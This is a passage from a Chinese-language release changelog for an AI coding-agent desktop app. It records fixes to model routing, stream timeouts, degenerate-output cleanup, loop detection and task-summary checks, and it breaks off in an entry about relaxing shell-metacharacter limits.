- **任务进度条移动到聊天内容区最下一行**：此前「任务进度」折叠条吸附在聊天窗口最上一行（会话标签栏上方），现移动到聊天内容显示区域的最下一行（消息列表底部、输入框上方），更贴近任务执行过程，展开勾选式步骤清单时不再遮挡顶部会话标签

## [1.0.133] - 2026-08-23

### 修复
- **任务总结多出残缺 `</summary-end` 标签**：模型在流中断或退化时输出缺 `>` 的 `</summary-end`，前端 `stripSummaryMarkers` 原正则要求有 `>` 匹配不到，残缺标签残留显示在总结正文里。现前后端同步兼容残缺标签：前端正则改为 `<\/?summary-end\s*>?`，后端 `strip_empty_link_refs` 补充剥离残缺/多余的任务总结标签，避免残留显示或进入下一轮反馈循环
- **`search_content`/`grep_search` 工具"运行中"永不结束**：两个工具用 `cmd.output().await` 无超时，当搜索超大目录（如整个项目搜 `function`）时 rg 长时间扫描，界面一直转圈。现加 60 秒超时保护（超时返回明确错误提示），并排除 node_modules/vendor/target/.git 等常见大目录，大幅减少扫描量
- **任务总结只有一句结论（"不是完整的结尾"）**：模型输出含 `<summary-start>`/`## 任务完成` 标题但正文只有一句结论的"敷衍总结"（如「结论 所有缺失功能已补全，系统功能完整。」），Goal Gate 规则 4 检测到强完成信号直接放行。现新增总结质量检查（规则 4.1）：提取总结正文，若过短（< 40 字符）且无任何分区标题，判定未完成并注入续写提示，要求按「完成的功能/模块、修改/新增的文件、测试与验证、遇到的问题与解决、遗留事项/后续建议、结论」分区补全

## [1.0.132] - 2026-08-23

### 修复
- **`read_file` 模型臆造路径导致调用失败**：模型常虚构整个路径（如读取 `csip-php/config/database.php`，而实际数据库配置在 `src/Core/Database.php`），仅扫描同目录返回空后模型只能继续瞎猜路径。现文件不存在时执行深度相似文件搜索（`find_similar_files_deep`）：以工作目录/最近存在祖先为根，有限深度（4 层）递归遍历，按文件名 stem 相似度匹配并优先常见源码扩展名，返回真实存在的候选路径（最多 3 条）作为错误提示，指引模型改用正确路径读取
- **`filesystem_read_file`（MCP 文件系统工具）未同步**：内置 MCP 的文件读取工具此前仍用旧 `find_similar_files`（仅同目录），现同步接入深度搜索逻辑，工作区文件工具与 MCP 工具共享一致的"文件不存在兜底"策略
- **任务"莫名其妙停止"（最终回复无总结）补漏**：上一轮（v1.0.129）修复了以"任务意图短语"开头的中断，但模型在调用过工具后、若以"评审/评估结论"等不含明确完成信号的内容收尾（既无 `<summary-start>`/`## 任务完成`，也无"已完成/完成了/done/completed/finished"等自然完成动词），Goal Gate 仍会放行导致任务提前停止、用户看不到任务总结。现新增规则 7.6：已调用工具的"执行类任务"其最终回复若既无标准总结、也无自然完成信号，判定未完成并注入续写提示，强制补一段规范的任务总结；同时对含明确完成动词的正常收尾放行，避免误伤正常结束

## [1.0.131] - 2026-08-23

### 修复
- **模型空链接刷屏的「单方括号变体」未被识别（补漏）**：实测 mimo 模型除 `[](pattern:...)` 双括号外，还会输出仅含单个 `[` 的退化形式——`[pattern:xxx|yyy)`、`[file_path:xxx)`（grep 工具 pattern 参数复读）以及流中断截断的未闭合形式 `[pattern:class TeacherController`、`[file_path:csip-php/src/Core/Response`。v1.0.130 的清洗正则以 `[](file_path|...)` 开头，匹配不到这些单方括号形式，导致垃圾内容仍残留。现前后端同步补充清洗：
  - 后端 `agent.rs::strip_empty_link_refs`：新增单方括号闭合变体 `[pattern:...` 与未闭合变体（`RegexBuilder.multi_line` 匹配到行尾）
  - 前端 `summary.ts::stripEmptyLinkRefs`：同步补充 `[pattern:`/`[file_path:`/`[intent:`/`[offset:`/`[path:`/`[content:` 单方括号清洗
  - 绝不影响有文本的正常链接 `[pattern 说明](https://...)`（含 `](` 的中括号内容）
- **`detect_empty_link_spam` 只统计 `[](` 双括号**：模型输出单方括号 `[pattern:` 刷屏时检测失效，垃圾仍写入历史 → 反馈循环继续。现改为统计 `[](` 与 `[pattern:`/`[file_path:` 等单方括号总数，超过阈值（8 处）同样判定退化
- **流式阶段 GUI 不理解空链接（补漏）**：v1.0.130 只在 `MarkdownRenderer`（单调/完成态）渲染前理解，但流式期间的实时文本（`ChatPanel` 的 `CollapsibleAssistantContent` 流式分支与 `ReasoningBlock` 思考段）走裸文本路径，海量 `[](...)`/`[pattern:...` 会实时刷屏，用户根本"看不下去"。现流式分支与思考段统一应用 `stripEmptyLinkRefs`，流式期间即干净

## [1.0.130] - 2026-08-23

### 修复
- **流式响应频繁中断（`error decoding response body: operation timed out`）**：根因是各提供商客户端设置了 120 秒全局超时（`.timeout(120)`）。reqwest 的全局 timeout 覆盖整个请求生命周期（含流式响应体读取），当模型推理（尤其思考模式）超过 120 秒时，reqwest 强制中断连接，触发 `stream_interrupted` → 自动续写 → 模型继续输出 → 再次超时的恶性循环。现移除客户端级全局 timeout：流式读取由 Agent 的 idle 超时（`stream_idle_timeout_secs`）保护，非流式读取由 `BODY_READ_TIMEOUT_SECS` 包裹保护，请求建立阶段由 `request_with_retry` 的 120s 超时保护，长流式响应不再被误杀
- **模型退化输出大量 `[](pattern:...)` 空链接与 `￼`（U+FFFC）占位符**：mimo 等模型在正文中复读工具调用轨迹式语法（`[](file_path:)`/`[](intent:)`/`[](offset:)`/`[](path:)`/`[](pattern:)`/`[](content:)`），前端 react-markdown 将其渲染为空 `<a>` 标签，浏览器以 U+FFFC 占位产生大量 `￼`。现前后端同步实现四步正则清洗（`strip_empty_link_refs` / `stripEmptyLinkRefs`）：
  - 后端 `agent.rs`：写入会话历史前清洗，避免模型在下一轮看到自己的复读轨迹而继续模仿（反馈循环）
  - 前端 `MarkdownRenderer`：渲染前清洗，消除空 `<a>` 与 U+FFFC 占位符
  - 匹配策略：content 组合引用（含 `)` 的 HTML 内容，用 `(?!\n\s*<)` 排除多行 HTML 中被换行+标签分隔的 `)`）、content 简单引用（后跟同行文本）、其他闭合空链接、未闭合空链接（流中断截断）
  - 绝不影响有文本的正常链接 `[文本](url)` 或图片 `![alt](url)`
- **后端清洗正则 panic**：`strip_empty_link_refs` 的 content 组合引用正则使用 lookahead `(?=...)`，标准 `regex` crate 不支持导致 `Regex::new().unwrap()` 运行时 panic。引入 `fancy-regex`（已在依赖树中编译）支持 lookahead，与前端正则保持一致
- **模型空链接刷屏退化（预防 + 兜底 + 历史清理）**：仅清洗显示仍会让模型继续复读数百行 `[](pattern:...)`。三层加固：
  - 系统提示词新增「禁止空链接伪语法」指令（`context.rs`），从源头阻止模型输出 `[](...)` 轨迹语法
  - 新增 `detect_empty_link_spam` 退化检测（`agent.rs`）：统计 `[](` 空链接出现次数，超过阈值（8 处）判定为刷屏退化，注入定向恢复提示（`empty_link` 提示），超过恢复上限终止任务。N-gram 检测无法捕获此类退化（每行内容不同）
  - 新增 `clean_history_empty_link_refs`：推理入口对会话历史整体清洗一次，兼容旧会话已污染的 history，打断「模型看到自己的复读轨迹 → 继续模仿」的反馈循环

## [1.0.129] - 2026-08-23

### 修复
- **任务执行中"莫名其妙结束"（无总结、无后续工具调用）**：根因是三层缺陷叠加——流式响应中途断开时系统静默吞掉错误（`finish_reason` 缺失导致自动续写不触发）→ 重复检测去重后保留的"前半"是「让我检查××功能：」这类任务中途叙述，却被直接当作最终回复放行 → Goal Gate 启发式走到"默认完成"分支放行，任务就此终止。三层防御修复：
  - 流中断标记：`collect_stream` 遇到流错误中断或 idle 超时放弃且未收到 `finish_reason` 时标记 `stream_interrupted`，纳入截断判断触发自动续写，并过滤中断产生的不完整工具调用
  - 去重意图把关：N-gram 去重保留的前半若以任务意图短语开头（如「让我…」「I need to…」），不再放行为最终回复，改为注入恢复提示重新推理，并同步替换会话历史中的重复内容
  - Goal Gate 兜底：最终回复以任务意图短语开头时判定"未完成"，注入续写提示强制回到执行循环
- **Markdown 文件预览渲染质量差（表格渲染失败）**：文件预览此前用裸 ReactMarkdown（无 GFM 插件），表格/任务列表/删除线等 GFM 语法完全不支持。现提取统一渲染组件 `MarkdownRenderer`，聊天消息与文件预览共用同一渲染管线：
  - 启用 remark-gfm：表格（细边框+交替行色+宽表横向滚动+长内容自动换行）、任务列表、删除线
  - 代码块语法高亮（Prism 明暗主题）与 Mermaid 图表渲染
  - 图片圆角描边、有序列表编号徽标、无序列表圆点样式
  - 文件预览不做 AI 输出格式修复（真实 Markdown 不需要中文序号转换等预处理）
- **既有测试编译缺陷**：补齐 `marketplace.rs` 三处测试构造缺失的 `manifest_cache` 字段（release 构建不编译测试代码故此前未暴露）

## [1.0.128] - 2026-08-23

### 修复
- **状态栏迭代次数分母硬编码为 50 的问题**：
  - `useAgent.ts`：`maxIterations` 初始化改为从后端配置 `get_config` 读取用户设置的 `max_iterations`，不再硬编码为 50
  - 新消息发送和清空事件时均从配置重新读取最大迭代次数
  - 新增 `config-reloaded` 事件监听，用户在设置中修改 `max_iterations` 后状态栏实时更新
- **状态栏迭代次数悬停提示**：鼠标悬停在 `Iter:x/y` 上时显示 `迭代次数：当前值/最大值`
- **状态栏 Ctx 上下文占用率显示不准确**：根因是内部估算字段 `budget.used` 仅跟踪静态系统提示与项目指令，不随对话历史累积；现改用模型 API 每次返回的真实 `prompt_tokens` 计算占用率，并通过 `context_capacity` 字段传递真实上下文窗口总容量，多轮对话后 Ctx 百分比如实增长
- **Text Loop Recovery 重复提示误报**：结构化表格中的纯符号 token（如 `✅`）被计入 N-gram 重复检测导致反复注入恢复提示；现过滤不含字母/汉字的纯符号 token，仅让实义词参与重复判定
- **任务总结内容优化**：统一收尾提示模板，要求按「完成功能/模块、修改的新文件、测试与验证、遇到的问题与解决、遗留事项/后续建议、结论」分区结构化输出，避免内容重复堆砌、结束语独立成段

## [1.0.127] - 2026-08-23

### 修复
- **彻底修复两种 HTTP 400 Bad Request 模型调用错误**：
  - **错误一 `Unsupported model minimax-m2.5`**（发给 mimo-v2.5 时报错）：根因是 Ecloud 提供商的默认模型 `minimax-m2.5` 被错误混入 mimo 提供商的 `available_models`，导致请求路由到不支持该模型的 mimo API
    - 修复一（治本）：`Config::load()` 启动时清洗跨提供商模型污染——当多个提供商默认模型互不相同时，各提供商 `available_models` 只保留自身默认模型，移除其他提供商的默认模型
    - 修复二（堵源头）：`set_config("default_model")` 保存时检查模型归属，若当前默认提供商不拥有该模型，自动把默认提供商切换到真正拥有该模型的提供商，杜绝后续污染
    - 修复三（兜底）：`router.rs` 新增 `chat_with_model` / `chat_stream_with_model_fallback`，当多个提供商声明同一模型且收到 "Unsupported model" 错误时，自动尝试下一个候选提供商
  - **错误二 `Invalid request parameters`**（发给 minimax-m2.5 时报错）：根因是会话历史中存在流式传输中断产生的**截断无效 JSON 工具调用参数**（如缺少闭合 `}`），随消息历史回传 API 导致请求参数校验失败
    - 修复一：`types.rs` 新增 `repair_json_arguments()`，尝试补全闭合后缀（`}`、`"}`、`"]}` 等）修复截断 JSON，无法修复时回退为空对象 `{}`
    - 修复二：`ChatRequest::new()` 构造请求时自动清洗消息历史中所有工具调用参数
    - 修复三：`agent.rs` 在助手消息写入会话历史前清洗 tool_calls 参数，防止新污染产生

## [1.0.126] - 2026-08-22

### 修复
- **彻底修复"让AI自行选择"把模型变成 `__cncoder_auto__` 的问题**：
  - 根因一：聊天框选择"让AI自行选择"时，前端以 `default_model` 持久化内部标记 `__cncoder_auto__`，旧版后端把它同步写入了默认提供商的 `model` 字段，导致 mimo 的 `mimo-v2.5` 被覆盖成 `__cncoder_auto__` 并随 API 请求发出
  - 根因二：上一轮修复仅改了源码，未编译进 v1.0.125 安装包，用户实际仍在运行旧逻辑
  - 修复：`set_config("default_model")` 现在拒绝把 `__cncoder_auto__` 写入提供商 `model`/`available_models`；`Config::load()` 启动时自动清洗历史被污染配置并写回磁盘；`rebuild_router` 与 `list_configured_providers` 均过滤该内部标记
- **修复配置迁移回退**：默认提供商模型为空时自动回退到用户配置的 `simple_model`（如 `mimo-v2.5`），并写回 `available_models` 保证前端可见

### 新增
- **提供商支持配置多个模型并指定默认模型**：
  - 新增 `save_provider` 后端命令，一次保存完整模型列表 + 默认模型
  - 添加/编辑提供商对话框重构为多模型管理：可手动添加多个模型、移除模型、点击"设为默认"指定默认模型
  - 过滤 `__cncoder_auto__` 等非法模型名，保证至少一个真实模型

## [1.0.125] - 2026-08-22

### 修复
- **彻底删除所有默认模型列表**：移除所有 ProviderConfig 构造函数中的默认 available_models，防止 GPT-5 等国际模型污染国内提供商
- **修复 build_provider_config 逻辑**：用户配置的 available_models 现在始终优先于默认列表
- **修复 is_model_available 逻辑**：当 available_models 为空时，所有模型默认可用

### 新增
- **铁律机制**：不允许出现任何国外不可用的大模型，所有模型必须由用户配置

## [1.0.124] - 2026-08-22

### 修复
- **修复 Ecloud 提供商模型显示错误**：Ecloud 作为自定义 OpenAI 提供商，之前错误显示了 deepseek 和 mimo 的模型，现在只显示 `minimax-m2.5`
- **修复 deepseek 提供商 model 字段错误**：之前 model 被错误设置为 `minimax-v2.5`，现已修正为 `deepseek-v4-pro`

### 新增
- **添加已配置提供商的修改功能**：在已配置提供商列表中新增编辑按钮，支持修改 API Key、Base URL、默认模型等配置
- **添加小米 Mimo 提供商支持**：在提供商选择下拉框中增加小米 Mimo 选项，模型列表包含 `mimo-v2.5` 和 `mimo-v2.5-pro`
- **提供商类型切换自动填充**：在添加/编辑提供商时，切换提供商类型会自动填充对应的模型列表和 Base URL

## [1.0.123] - 2026-08-21

### 修复
- **修复 simple_model/complex_model 保存后失效问题**：
  - 在后端 `AppConfig` 结构体中添加 `simple_model` 和 `complex_model` 字段
  - 在 `get_config()` 中正确返回这两个字段，确保前端能读取已保存的模型选择
  - 现在保存后重新打开设置，模型选择不会再显示为"未设置"

- **修复 Agent 超时问题**：
  - 修复用户配置文件中 mimo provider 的 model 字段被错误设置为 `__cncoder_auto__` 的问题
  - `__cncoder_auto__` 是状态标记而非真实模型名，错误使用会导致模型调用失败或陷入循环

### 优化
- **重构模型配置界面**：
  - 移除主界面的 API Key 输入表单，改为通过模态对话框管理提供商
  - 添加独立的"保存全局设置"按钮，用于保存上下文窗口、超时等参数
  - 添加独立的"保存模型选择"按钮，用于保存简单/复杂任务模型

## [1.0.122] - 2026-08-21

### 修复
- **分离模型选择保存与模型配置保存**：解决了选择简单/复杂任务模型后保存失败的问题。
  - 新增独立的"保存模型选择"按钮：用于保存简单/复杂任务模型选择，无需测试连接
  - 原"保存配置"按钮改名为"保存模型配置"：用于保存提供商、API Key 等配置，需要测试连接
  - 两种保存操作独立执行，互不影响

### 优化
- **保存按钮语义明确**：
  - "保存模型选择"：仅保存 simple_model 和 complex_model，无需连接测试
  - "保存模型配置"：保存所有模型相关配置（提供商、API Key、超时等），需测试连接

## [1.0.121] - 2026-08-21

### 修复
- **隐藏内部模型标识符**：从前端模型列表中过滤 `__cncoder_auto__` 内部标识符
  - 在 `list_available_models` 中添加过滤，主聊天面板模型选择器不再显示该选项
  - 在 `list_configured_providers` 中添加过滤，设置页面的简单/复杂任务模型下拉列表不再显示该选项
  - 后端逻辑保留 `__cncoder_auto__` 用于内部路由决策，但不对用户可见

## [1.0.120] - 2026-08-21

### 修复
- **超时检测逻辑根本性修复**：解决了模型频繁误触发超时的问题。
  - **迭代开始时重置计时器**：`last_content_instant` 在每次迭代开始时重置，确保超时只度量单次迭代内的时间
  - **超时检查移至推理完成后**：不再在迭代开始时检查超时（此时计时器刚重置必不超时），改为推理完成后检查
  - **仅病态行为才触发超时**：只有当模型表现出病态行为（重复相同工具调用或纯思考）且超时才触发。工具调用变化说明模型在正常推进任务，即使耗时长也不会被误杀
  - **工具调用变化即视为进展**：工具调用签名变化时重置计时器，避免正常探索序列（如 search_files→read_file）被误判为超时

- **超时值统一为 180s**：修复了用户配置文件中残留的 90s 超时值

## [1.0.119] - 2026-08-21

### 修复
- **简单/复杂任务模型下拉列表为空**：修复了当用户配置了自定义提供商或默认提供商模型列表为空时，简单任务模型和复杂任务模型下拉列表不显示可用模型的问题。
  - 收集所有已配置提供商的可用模型（`configuredProviders`），而非仅使用当前默认提供商的模型列表
  - 同时包含自定义提供商（`customProviders`）的模型列表
  - 当暂无可用模型时显示友好提示信息

## [1.0.118] - 2026-08-21

### 新功能
- **模型病态自动恢复机制**：当模型长时间（180s）无正文输出触发超时或工具调用循环检测时，AI 会自动尝试切换到备选模型继续执行，而非立即停止任务。
  - **智能模型切换**（agent.rs）：`try_model_recovery()` 方法检测到模型病态时，自动将 simple 模型切换到 complex 模型，或将 complex 模型切换到 simple 模型
  - **双向恢复策略**：如果当前使用简单任务模型，自动尝试复杂任务模型；反之亦然。只有一个可用模型时才直接停止
  - **双重检测路径**：180s 超时和工具调用循环检测（默认 8 次迭代）均支持模型恢复
  - **用户通知**：模型切换时通过 Warning 事件告知用户「检测到模型异常，自动切换到 XX 继续执行」
  - **无限重试保护**：`model_recovery_attempted` 标志确保最多尝试一次模型切换，防止无限循环

### 设计要点
- 超时时间统一为 180s（已在 v1.0.114 修正）
- 只有检测到模型病态时才触发恢复机制
- 恢复成功后重置所有超时计数器，继续正常执行
- 已尝试恢复但仍失败则正常停止任务

### 测试
- cncoder-models 205 个测试通过；cncoder-core 1811 个测试通过；前端 191 个测试通过

## [1.0.117] - 2026-08-21

### 新功能
- **智能模型选择机制（"让AI自行选择"）**：实现了基于任务复杂度的自动模型选择系统，支持在聊天框选择"让AI自行选择"选项后，AI 根据任务简单/复杂程度自动选择最合适的模型。
  - **聊天框新增"让AI自行选择"选项**（ChatPanel.tsx）：在模型选择下拉框中固定顶部位置添加该选项，用户选择后持久化到配置
  - **设置新增简单/复杂任务模型配置**（Settings.tsx）：在模型设置区域末尾新增两个配置项，用户可分别设置简单任务模型和复杂任务模型
  - **智能路由逻辑**（router.rs）：`route_auto_select()` 方法根据用户输入判断任务复杂度（简单/中等/复杂/探索），优先使用对应的配置模型
  - **双向回退机制**（router.rs）：当主模型不可用时自动回退到备选模型；两个都不可用时回退到默认提供商
  - **模型切换通知**（agent.rs）：当发生模型回退时，通过 Warning 事件明确告知用户当前使用的模型已切换
  - **配置持久化**（config.rs / lib.rs）：新增 `simple_model` 和 `complex_model` 配置字段，Tauri 命令支持读写
  - **线程安全修复**（router.rs）：将 `RefCell<RouteInfo>` 改为 `Mutex<RouteInfo>`，解决 `tokio::spawn` 中 `Send` trait 未实现导致的编译错误

### 设计要点
- 聊天框手动选择的模型优先级高于"让AI自行选择"设置
- 只有当用户明确选择"让AI自行选择"时，智能路由才会生效
- 回退发生时，前端会显示「🔄 模型已自动切换：原因说明」的 Warning 提示

### 测试
- cncoder-models 205 个测试通过；cncoder-core 1811 个测试通过；前端 191 个测试通过

## [1.0.116] - 2026-08-21

### 修复
- **edit_file / multi_edit 工具在中文字符场景下 panic "char boundary"（executor.rs）**：当 `edit_file` 或 `multi_edit` 工具操作包含中文等多字节字符的文件时，可能因字符边界问题导致 Rust panic。本次修复：
  - **multi_edit search_from 字符边界保护**（executor.rs）：`multi_edit` 工具在查找第 N 次匹配时，`search_from` 变量在每次迭代后被更新为 `search_from + pos + old_text.len()`，当 `old_text` 包含中文（如"删除"为 6 字节）时，更新后的 `search_from` 可能落在多字节字符中间，导致 `content[search_from..]` 切片 panic。已在循环前和每次更新后都添加 `clamp_to_char_boundary` 钳制
  - **execute_edit_file unwrap() 安全化**（executor.rs）：将两处 `.unwrap()` 调用（`range_content.find()` 和 `normalized_content.find()`）替换为 `.ok_or_else()`，在极端边界情况下返回错误而非 panic
  - **replace_range 前置安全验证**（executor.rs）：在三处 `replace_range` 调用前添加 `start >= end` 和字符边界检查，双重保险防止 panic
  - **测试期望值修正**（executor.rs）：`test_map_fuzzy_pos_to_original_chinese` 和 `test_map_fuzzy_pos_to_original_chinese_indented` 修正为正确的 UTF-8 字节长度断言
  - 全部 765 项工具测试、1811 项核心测试、205 项模型测试通过

### 测试
- cncoder-tools 765 个测试通过；cncoder-core 1811 个测试通过；cncoder-models 205 个测试通过

## [1.0.115] - 2026-08-21

### 修复
- **模型首次调用报 HTTP 406 "model_not_found"（router.rs / provider.rs）**：用户配置非 OpenAI provider（如 deepseek）并自定义 `default_model` 时，`create_provider_from_entry` 覆盖了 `default_model` 但未同步更新 `available_models` 列表，导致 `is_model_available()` 返回 `false`。加上 `chat_with_model` 回退到默认 provider 时未将模型名改为该 provider 的 `default_model`，直接将不支持的模型名（如 `gpt-5-mini` 发给 deepseek）传给 API，触发 HTTP 406 错误。本次修复：
  - **`is_model_available()` 增强**（provider.rs）：除检查 `available_models` 列表外，将 provider 的 `default_model` 也视为始终可用——`default_model` 是 provider 原生支持的默认模型，不应被 `available_models` 列表排除
  - **`chat_with_model` 回退修复**（router.rs）：找不到支持目标模型的 provider 时，回退到默认 provider 的同时，将 `request.model` 替换为默认 provider 的 `default_model`，确保传递给 API 的模型名是该 provider 实际支持的
  - **路由逻辑统一**（router.rs）：将 `route()`、`chat_with_model()`、`route_and_chat_stream()` 中所有直接访问 `provider.config().available_models.contains()` 的代码改为调用 `provider.is_model_available()`，确保 default_model 在所有路由路径上都被视为可用

### 测试
- cncoder-models 205 个测试通过；cncoder-core 1811 个测试通过

## [1.0.114] - 2026-08-21

### 修复
- **子代理首次调用模型报 HTTP 406 "model_not_found"（subagent.rs）**：当用户通过前端切换到非默认 provider 的模型时，父代理的 `model_name()` 返回该模型名，但 `SubagentManager` 使用的是**默认 provider**。若所选模型不在默认 provider 的 `available_models` 列表中（如用户选择了 deepseek 模型但默认 provider 是 OpenAI），API 会返回 HTTP 406 `model_not_found`，导致 task 工具、代码审查、简化分析等所有子代理功能一启动即失败。本次在 `select_model()` 中新增**模型可用性检查**：所选模型不在 provider 可用列表时，自动回退到 provider 的默认模型（`default_model`），确保子代理始终能正常调用

### 测试
- cncoder-core 全部 1811 个测试通过；新增 `test_select_model_unavailable_fallback` 回归测试，验证不可用模型时的回退行为

## [1.0.113] - 2026-08-21

### 修复
- **工具调用循环检测过于激进，正常探索被误判为"循环"而停止任务（agent.rs）**：v1.0.111 引入的 `max_consecutive_no_content_iterations` 仅按"连续无正文迭代次数"计数，任何无正文迭代（无论是否在推进任务）都会递增。用户实测：模型执行 `search_files → read_file → ...` 的正常探索序列时，连续 4 次迭代未输出正文即被误判为"工具调用循环"而自动停止任务。本次修复：
  - **新增工具调用签名跟踪**：新增 `tool_calls_signature()` 辅助函数，基于工具名+参数哈希生成每次推理的工具调用签名。主循环仅当**连续调用相同工具**（签名不变）或**纯思考无工具调用**时才递增计数；工具调用发生变化（正在推进任务，如 `search_files` → `read_file` → 不同文件）即视为正常进展并重置计数，正常探索序列不再被误判
  - **提高默认阈值**：`max_consecutive_no_content_iterations` 默认值从 4 提高到 **8**（用户 config.toml 同步更新为 8），仅在连续 8 次重复相同工具调用或纯思考时才判定为病态循环
- **上下文压缩机制验证**：排查"无限思考是否与上下文超长且不自动压缩有关"。确认 4 层压缩管线（工具结果截断 → 历史裁剪 → 微压缩 → LLM 摘要）工作正常：`step_build_prompt` 已改用 `needs_compaction_for_messages` 基于**实际消息列表**估算 Token（修复了 `budget.used` 不随消息累积更新导致压缩永不触发的 bug），达到阈值（默认 80% 容量）即自动压缩并推送可见提示。无限思考的根因是模型行为而非压缩失效

### 测试
- cncoder-core 1810 个测试全部通过；新增 `tool_calls_signature` 回归测试（相同调用同签名、不同参数/工具不同签名、空列表稳定签名）

## [1.0.112] - 2026-08-21

### 修复
- **task 工具（子代理）一启动即失败（agent.rs）**：`execute_task_tool`、`execute_review`、简化分析三处子代理配置中**硬编码**了 `deepseek-v4-flash`（simple_model）和 `claude-sonnet-4-20250514`（complex_model）。当用户当前 provider 不支持这些模型时，子代理一启动就返回 HTTP 400 `Unsupported model deepseek-v4-flash`，导致 task 工具直接失败。本次将三处子代理的模型选择统一改为使用**父代理当前模型**（`self.model_name()`），保证子代理使用的模型一定是用户 provider 支持的，task 工具可正常执行
- **task 工具失败后模型陷入长思考**：task 失败后模型收到失败结果仍持续思考不产出正文，v1.0.111 的 180s 无正文超时已能自动停止任务（比 v1.0.110 的 600s 快 3 倍以上）；本次修复 task 失败根因后，该场景不再触发

### 测试
- cncoder-core 全部测试通过（含 54 个子代理测试）

## [1.0.111] - 2026-08-21

### 修复
- **模型陷入"工具调用循环"时仍会卡住约 10 分钟（agent.rs）**：v1.0.110 的会话级 `no_content_timeout_secs`（默认 600s）虽然能兜底"思考→工具调用→再思考"的跨流循环，但 600s 太久——用户实测卡住 10 分钟后任务才恢复/中断，期间窗口假死、停止按钮无响应。本次双管齐下大幅缩短卡顿窗口：
  - **缩短会话级无正文超时**：`no_content_timeout_secs` 默认值从 600s 调整为 **180s**（3 分钟），模型连续 3 分钟仅思考/工具调用而无正文 Token 即自动终止任务
  - **新增连续无正文迭代计数检测**：新增 `max_consecutive_no_content_iterations`（默认 **8** 次），在主循环中统计"连续多少次迭代 Inferring 步骤未产出正文 Token"。每次迭代都是一次完整模型往返（通常数秒~数十秒），8 次迭代远快于 180s 纯时间超时，能更快识别并中断"工具调用循环"（如反复 `read_file` 同一文件）。产出正文即清零计数，不影响正常多步任务
- **工具卡片永久显示"运行中"（lib.rs）**：v1.0.110 中 `ToolCallStarted` 与 `ToolCallFinished` 共用一个 100ms 限流计时器，`read_file` 等快速工具调用（<100ms 完成）的 finished 事件被限流丢弃，前端永远收不到完成通知，卡片一直显示"运行中"。本次分离两个计时器，`ToolCallFinished` **永不限流**，确保前端始终能收到工具调用完成通知
- **任务中断后残留工具卡片仍显示"运行中"（前端）**：任务被中断（用户停止/自动停止/出错）时，在途工具调用没有 `tool_call_finished` 事件，卡片会永久显示"运行中"。本次为工具卡片新增 **interrupted（已中断）** 状态：处理 `done`/`error` 终止事件时，将所有仍处于 running 状态的工具卡片自动标记为"已中断"（灰色删除线），避免误导

### 测试
- cncoder-core 1808 个、前端 191 个测试全部通过；新增「done/error 事件将残留 running 工具卡片标记为 interrupted」「已完成的工具卡片不受 done 事件影响」等前端回归测试

## [1.0.110] - 2026-08-20

### 修复
- **窗口冻结仍未解决，且"停止思考"按钮失效**：v1.0.109 的四层加固仍无法阻止冻结。本次定位到两个根因并彻底修复：
  - **根因一：前端同步重渲染级联阻塞主线程（useAgent.ts）**：此前 `tool_call_started/finished`、`state_changed`、`iteration_progress` 等事件在 Tauri IPC 监听回调中**同步**调用 `flush()` → `setEvents()` → React 重渲染 → ChatPanel `useEffect` 同步调用 `setSessions()` → 再次重渲染，形成同步级联链。模型陷入"思考+工具调用循环"时事件洪泛，主线程被该级联完全阻塞，`stopInference` 的 `invoke` 无法派发，停止按钮看似无效。本次**移除所有 `immediate=true`，所有事件统一走 rAF 批处理**（`flush()` 最多每帧调用一次），级联链被限制在帧率内，主线程在各帧之间始终有机会处理 paint 与 IPC 消息，停止按钮恢复响应
  - **根因二：60s 纯思考超时在"思考+工具调用循环"中永不触发（agent.rs）**：v1.0.109 的 `thinking_only_timeout` 计时器在收到 thinking 增量时也会重置，而冻结场景正是模型持续输出 thinking（数据持续流动），计时器被不断刷新导致超时永远失效，Agent 一直空转到总超时（1800s）才被中断（日志证实多次 "Agent 运行超时 (1800s)"）。本次重构为**无正文输出超时**：仅正文 Token 重置计时器，thinking/工具调用只标记 `has_any_output`，模型连续 60s 只思考/调用工具不产出正文即强制中断本次推理
  - **会话级无正文输出超时兜底（agent.rs）**：新增 `no_content_timeout_secs`（默认 600s），在主循环层面监控正文 Token 产出。模型可能陷入"思考→工具调用→再思考"的跨流循环（每个流都很短、以工具调用结束，单流 60s 超时无法触发），本字段在 run 循环层面兜底，连续 600s 无正文输出即自动终止任务并提示用户
  - **工具调用事件限流（lib.rs）**：`tool_call_started/finished` 事件增加 100ms 限流（与 thinking/command_output 一致），模型陷入工具调用循环时数百次工具调用事件不再逐条冲击 IPC 与前端渲染主线程，被限流的事件仍完整持久化

### 测试
- cncoder-core 1808 个、前端 188 个测试全部通过

## [1.0.109] - 2026-08-20

### 修复
- **任务执行中窗口冻结（无法拖动/最小化/最大化/关闭）**：模型陷入"无限思考"死循环时，高频 thinking 事件洪泛前端 IPC 与渲染主线程，且思考内容无限增长导致 DOM 爆炸，无边框窗口（标题栏由 WebView 渲染）因此整体假死。本次从后端到前端四层加固：
  - **纯思考超时检测（agent.rs）**：新增 `thinking_only_timeout_secs`（默认 60s），模型持续输出 reasoning 但 60s 内无任何 Token/工具调用产出时，强制中断本次推理并提示用户，从根源上终止"无限思考"死循环（此前 idle 超时与总超时都因 thinking 数据持续流动而无法兜底）
  - **思考增量限流（agent.rs）**：高频率 thinking 增量按 50ms 合并为一条事件（缓冲超 200 字符立即冲刷），单次任务 5000+ 条 Thinking 事件不再逐条冲击事件通道
  - **前端推送限流（lib.rs）**：事件消费循环对 thinking 事件做第二层降频（100ms 内最多推送一条到前端），被限流的内容仍完整持久化，保证会话回放不丢失
  - **前端渲染加固（useAgent/ChatPanel/chatTransformers）**：rAF 批处理时合并同一帧内连续 thinking 事件（内容拼接不丢失）；流式期间仅展开最近 3 段思考、更早段落自动折叠为 60 字预览；思考内容总长截断到最近 200,000 字符，防止超长字符串导致 join/渲染/内存失控

### 测试
- 新增「超长 thinking 累积时 reasoning 被截断到最近 200000 字符」前端回归测试；cncoder-core 1808 个、前端 188 个测试全部通过

## [1.0.108] - 2026-08-20

### 优化
- **取消 shell 元字符"一刀切"禁止，改为精确拦截高危模式**：此前系统提示词禁止在 `run_command` 中使用任何 shell 元字符（`&&`、`||`、`|`、`;`、`>`、`<`、反引号、`$()` 等），一次只能执行一条命令，批量/管道操作只能改用 `run_python`/`run_javascript`，导致简单串联也要多次调用、效率极低。本次重新分析安全模型后调整策略：
